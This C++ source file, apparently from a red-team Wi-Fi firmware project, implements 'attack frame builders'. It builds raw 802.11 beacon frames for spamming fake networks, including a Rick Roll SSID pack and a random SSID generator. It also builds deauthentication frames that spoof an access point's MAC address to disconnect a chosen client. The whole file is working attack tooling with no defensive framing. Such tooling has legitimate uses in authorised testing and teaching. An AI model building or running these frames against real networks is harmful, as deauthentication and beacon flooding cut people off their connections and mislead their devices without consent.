// Wi-Fi attack frame builders — implementation of wifi_frames.h.
// See that header for provenance: original implementation of the
// standard, publicly specified IEEE 802.11 beacon / deauthentication
// frame formats (ESP32Marauder is the parity winner for M104/M125,
// MIT; the verbatim port is still owed — docs/PROVENANCE.md).
#include "red/wifi_frames.h"

namespace {

void put_u16le(std::vector<uint8_t> &f, uint16_t v) {
    f.push_back(static_cast<uint8_t>(v & 0xFF));
    f.push_back(static_cast<uint8_t>((v >> 8) & 0xFF));
}
void put_mac(std::vector<uint8_t> &f, const uint8_t mac[6]) {
    f.insert(f.end(), mac, mac + 6);
}
void put_tag(std::vector<uint8_t> &f, uint8_t id, const uint8_t *data, std::size_t len) {
    f.push_back(id);
    f.push_back(static_cast<uint8_t>(len));
    f.insert(f.end(), data, data + len);
}

} // namespace

const uint8_t kBroadcastMac[6] = {0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF};

std::vector<uint8_t> build_beacon_frame(const std::string &ssid,
                                        const uint8_t bssid[6],
                                        uint8_t channel) {
    std::vector<uint8_t> f;
    // Frame control: type 0 (mgmt), subtype 8 (beacon). Duration 0.
    put_u16le(f, 0x0080);
    put_u16le(f, 0);
    put_mac(f, kBroadcastMac);  // addr1: broadcast destination
    put_mac(f, bssid);          // addr2: source = BSSID
    put_mac(f, bssid);          // addr3: BSSID
    put_u16le(f, 0);            // sequence control
    // Fixed parameters: timestamp (0), beacon interval 100 TU, caps:
    // ESS + privacy bit clear (open) = 0x0001.
    for (int i = 0; i < 8; ++i) f.push_back(0);
    put_u16le(f, 100);
    put_u16le(f, 0x0001);
    // Tagged: SSID (0), supported rates (1), DS parameter set (3).
    const std::string s = ssid.substr(0, 32);
    put_tag(f, 0, reinterpret_cast<const uint8_t *>(s.data()), s.size());
    static const uint8_t kRates[] = {0x82, 0x84, 0x8B, 0x96, 0x0C, 0x12, 0x18, 0x24};
    put_tag(f, 1, kRates, sizeof(kRates));
    put_tag(f, 3, &channel, 1);
    return f;
}

std::vector<uint8_t> build_deauth_frame(const uint8_t ap[6],
                                        const uint8_t client[6]) {
    std::vector<uint8_t> f;
    put_u16le(f, 0x00C0);  // mgmt / deauthentication
    put_u16le(f, 0);
    put_mac(f, client);  // addr1: destination station
    put_mac(f, ap);      // addr2: source = AP
    put_mac(f, ap);      // addr3: BSSID
    put_u16le(f, 0);
    put_u16le(f, 7);  // reason 7: class 3 frame from nonassociated STA
    return f;
}

const std::vector<std::string> &rickroll_ssid_pack() {
    // Themed pack inherited from deduped M127 (Rick Roll beacon).
    static const std::vector<std::string> kPack = {
        "Never Gonna Give You Up",
        "Never Gonna Let You Down",
        "Never Gonna Run Around",
        "And Desert You",
        "Never Gonna Make You Cry",
        "Never Gonna Say Goodbye",
        "Never Gonna Tell A Lie",
        "And Hurt You",
    };
    return kPack;
}

std::string random_ssid(uint32_t &rng_state) {
    // xorshift32 — deterministic for host tests; the caller seeds it.
    auto next = [&rng_state]() {
        rng_state ^= rng_state << 13;
        rng_state ^= rng_state >> 17;
        rng_state ^= rng_state << 5;
        return rng_state;
    };
    if (rng_state == 0) rng_state = 0x9E3779B9u;
    static const char kChars[] =
        "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789";
    const std::size_t len = 8 + (next() % 9);  // 8..16 chars
    std::string s;
    s.reserve(len);
    for (std::size_t i = 0; i < len; ++i) s.push_back(kChars[next() % 62]);
    return s;
}
